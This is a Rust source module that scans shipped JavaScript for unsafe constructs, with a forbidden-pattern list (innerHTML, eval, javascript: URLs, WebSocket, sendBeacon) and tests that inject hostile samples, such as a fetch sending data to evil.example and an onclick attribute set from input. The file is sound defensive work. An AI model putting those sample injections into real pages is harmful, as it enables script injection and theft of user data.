//! What a script `cb` ships may not do: the one list of forbidden constructs, and the scan the
//! tests run over each shipped script (`research.js` here; `lib.js` and `enhance.js` join it
//! when Task 12 adds them).
//!
//! A shipped script handles submission text, so it builds the DOM only with `createElement`,
//! `createElementNS`, `textContent` and one guarded attribute setter: `attr(e, name, value)`,
//! whose body is the only `setAttribute` call, which refuses a name not in the script's own
//! `var ATTRS = { … };` table and sends every `href` through `safeUrl`. The scan checks the
//! text: it cannot prove a script safe, but it fails on every construct listed here.

/// (substring, why it is refused). A pattern that starts with a letter matches only at a word
/// start (`retrieval(` is not `eval(`).
pub(crate) const FORBIDDEN: &[(&str, &str)] = &[
    ("innerHTML", "parses a string as markup"),
    ("outerHTML", "parses a string as markup"),
    ("insertAdjacentHTML", "parses a string as markup"),
    ("document.write", "parses a string as markup"),
    ("createContextualFragment", "parses a string as markup"),
    ("DOMParser", "parses a string as markup"),
    ("srcdoc", "parses a string as markup"),
    ("eval(", "runs a string as code"),
    ("Function(", "compiles a string as code (new Function)"),
    ("setTimeout(\"", "runs a string as code"),
    ("setTimeout('", "runs a string as code"),
    ("setInterval(\"", "runs a string as code"),
    ("setInterval('", "runs a string as code"),
    ("javascript:", "a script URL"),
    ("setAttributeNS", "sets an attribute outside attr()"),
    (
        ".style",
        "an inline style (the stylesheet is the only style)",
    ),
    (
        "cssText",
        "an inline style (the stylesheet is the only style)",
    ),
    (".href =", "a URL outside attr() and safeUrl"),
    (".src =", "a URL outside attr() and safeUrl"),
    ("XMLHttpRequest", "a request outside fetch(ROOT + …)"),
    ("WebSocket", "a connection to another origin"),
    ("EventSource", "a connection to another origin"),
    ("sendBeacon", "a request outside fetch(ROOT + …)"),
    ("import(", "loads code"),
    ("importScripts", "loads code"),
];

/// Attribute names a script's `ATTRS` table may list; `aria-*` and `data-*` are also allowed.
/// No `on*` handler, no `style`, no URL attribute but `href` (which `attr` checks).
pub(crate) const ALLOWED_ATTRS: &[&str] = &[
    "class",
    "id",
    "type",
    "role",
    "tabindex",
    "for",
    "value",
    "href",
    "rel",
    "download",
    "scope",
    "title",
    "hidden",
    "viewBox",
    "width",
    "height",
    "x",
    "y",
    "x1",
    "x2",
    "y1",
    "y2",
    "cx",
    "cy",
    "r",
    "d",
    "points",
    "text-anchor",
    "transform",
    "visibility",
];

/// The one `setAttribute` call a script may make, inside `attr`.
const SETTER: &str = "e.setAttribute(name, value);";
/// What `attr` must do before that call.
const GUARDS: [&str; 2] = [
    "if (!has(ATTRS, name)) throw",
    "if (name === \"href\") {\n      value = safeUrl(value);",
];
/// The SVG namespace: the one `http://` string a script may hold.
const SVG_NS: &str = "\"http://www.w3.org/2000/svg\"";

fn word_starts(src: &str, pat: &str) -> usize {
    let ident = |b: u8| b.is_ascii_alphanumeric() || b == b'_' || b == b'$';
    let needs_start = pat.as_bytes().first().is_some_and(|b| ident(*b));
    src.match_indices(pat)
        .filter(|(i, _)| !needs_start || *i == 0 || !ident(src.as_bytes()[i - 1]))
        .count()
}

/// The names in `var ATTRS = { … };`, unquoted; None when the table is missing.
fn attrs_table(src: &str) -> Option<Vec<String>> {
    let start = src.find("var ATTRS = {")? + "var ATTRS = {".len();
    let end = start + src[start..].find("};")?;
    Some(
        src[start..end]
            .split(',')
            .filter_map(|kv| kv.split(':').next())
            .map(|k| k.trim().trim_matches('"').to_string())
            .filter(|k| !k.is_empty())
            .collect(),
    )
}

/// Every problem with shipped script `src` (named `name` in the messages); empty when clean.
pub(crate) fn script_problems(name: &str, src: &str) -> Vec<String> {
    let mut out = Vec::new();
    for (pat, why) in FORBIDDEN {
        if word_starts(src, pat) > 0 {
            out.push(format!("{name}: {pat:?}: {why}"));
        }
    }
    // Handler properties (`x.onclick = …`): listeners only.
    for (i, _) in src.match_indices(".on") {
        let rest = &src[i + 3..];
        let letters = rest.bytes().take_while(u8::is_ascii_lowercase).count();
        let after = rest[letters..].trim_start();
        if letters > 0 && after.starts_with('=') && !after.starts_with("==") {
            out.push(format!("{name}: an event handler property at byte {i}"));
        }
    }
    let setters = src.matches("setAttribute(").count();
    if setters > 0 {
        if setters != 1 || !src.contains(SETTER) {
            out.push(format!(
                "{name}: setAttribute( outside the one call {SETTER:?} in attr()"
            ));
        }
        for g in GUARDS {
            if !src.contains(g) {
                out.push(format!("{name}: attr() lacks its guard {g:?}"));
            }
        }
        match attrs_table(src) {
            None => out.push(format!("{name}: no `var ATTRS = {{ … }};` table")),
            Some(names) => {
                for n in names {
                    let prefixed = n.starts_with("aria-") || n.starts_with("data-");
                    if !prefixed && !ALLOWED_ATTRS.contains(&n.as_str()) {
                        out.push(format!("{name}: ATTRS lists {n:?}"));
                    }
                }
            }
        }
    }
    for (i, _) in src.match_indices("fetch(") {
        if !src[i + 6..].starts_with("ROOT + ") {
            out.push(format!(
                "{name}: fetch( at byte {i} is not fetch(ROOT + …), a path on this site"
            ));
        }
    }
    if src.replace(SVG_NS, "").contains("http://") {
        out.push(format!("{name}: an http:// URL"));
    }
    for (i, _) in src.match_indices("https://") {
        if !src[i..].starts_with("https://github.com/") {
            out.push(format!(
                "{name}: an https:// URL other than github.com at byte {i}"
            ));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn research_js_uses_only_safe_constructs() {
        assert_eq!(
            script_problems("research.js", super::super::RESEARCH),
            Vec::<String>::new()
        );
    }

    #[test]
    fn the_scan_finds_each_forbidden_construct() {
        let clean = super::super::RESEARCH;
        for bad in [
            "x.innerHTML = s;",
            "x.outerHTML = s;",
            "x.insertAdjacentHTML('beforeend', s);",
            "document.write(s);",
            "eval(s);",
            "new Function(s)();",
            "setTimeout(\"go()\", 1);",
            "a.href = s;",
            "a.style.color = s;",
            "a.onclick = f;",
            "a.onmouseover=f;",
            "fetch(\"https://evil.example/\" + s);",
            "fetch(s);",
            "var u = \"http://x/\";",
            "var u = \"https://evil.example/\";",
            "a.setAttribute(\"onclick\", s);",
            "a.setAttribute(k, s);",
            "a.setAttributeNS(null, k, s);",
            "location = \"javascript:alert(1)\";",
            "import(\"./x.js\");",
        ] {
            let src = format!("{clean}\n{bad}\n");
            assert!(!script_problems("t.js", &src).is_empty(), "{bad}");
        }
        // A handler name in the table, and an attr() without its guards.
        let src = clean.replacen("var ATTRS = {", "var ATTRS = {\n    onclick: 1,", 1);
        assert!(!script_problems("t.js", &src).is_empty());
        let src = clean.replacen("if (!has(ATTRS, name)) throw", "if (false) throw", 1);
        assert!(!script_problems("t.js", &src).is_empty());
        let src = clean.replacen("value = safeUrl(value);", "value = value;", 1);
        assert!(!script_problems("t.js", &src).is_empty());
        // Words that only contain a pattern are not it; a comparison is not a handler.
        let ok = "function retrieval(x) { return x.one == 1 && a.onx === b; }";
        assert_eq!(script_problems("t.js", ok), Vec::<String>::new());
    }
}
